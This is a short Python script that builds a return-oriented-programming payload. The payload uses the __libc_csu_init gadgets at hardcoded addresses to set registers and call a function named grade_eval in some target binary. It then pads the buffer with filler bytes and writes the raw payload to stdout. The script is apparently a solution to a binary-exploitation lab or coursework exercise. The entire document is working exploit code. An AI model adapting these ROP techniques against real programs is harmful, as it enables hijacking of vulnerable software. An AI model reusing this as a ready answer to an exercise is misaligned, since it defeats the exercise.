import struct
import sys
grade_eval_addr = 0x401677
csu_pop_addr    = 0x40189b
csu_call_addr   = 0x401880

stack_addr      = 0x7fffffffd020

payload = b""

payload += struct.pack('<Q', csu_pop_addr)
payload += struct.pack('<Q', 1)                     # rbp = 1
payload += struct.pack('<Q', stack_addr + 0x160)    # r12
payload += struct.pack('<Q', 4)                     # r13 = 4
payload += struct.pack('<Q', 0)                     # r14 = 0
payload += struct.pack('<Q', 0)                     # r15 = 0
payload += struct.pack('<Q', csu_call_addr)
payload += struct.pack('<Q', grade_eval_addr)

payload = payload.ljust(0x100, b'A')
payload += struct.pack('<I', 0xa8)
payload += b'B' * 4

sys.stdout.buffer.write(payload)